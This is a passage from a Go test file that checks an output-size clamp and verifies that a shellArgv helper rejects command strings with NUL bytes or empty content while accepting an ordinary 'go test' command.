	if len(out) < 1024 {
		t.Fatalf("the command produced only %d bytes, so the clamp cannot be seen", len(out))
	}
}

// shellArgv's own NUL guard is what stops a NUL reaching the process, so it is
// tested directly rather than through the handler that has a second check.
func TestShellArgvRefusesANulByte(t *testing.T) {
	for _, c := range []string{"echo\x00hi", "\x00", "go test\x00"} {
		if _, err := shellArgv(c); err == nil {
			t.Errorf("shellArgv(%q) accepted a NUL byte", c)
		}
	}
	if _, err := shellArgv("go test ./..."); err != nil {
		t.Errorf("shellArgv rejected an ordinary command: %v", err)
	}
}

func TestShellArgvRefusesAnEmptyCommand(t *testing.T) {
	for _, c := range []string{"", "   ", "\t\n"} {
		if _, err := shellArgv(c); err == nil {
			t.Errorf("shellArgv(%q) accepted an empty command", c)
		}
	}
}
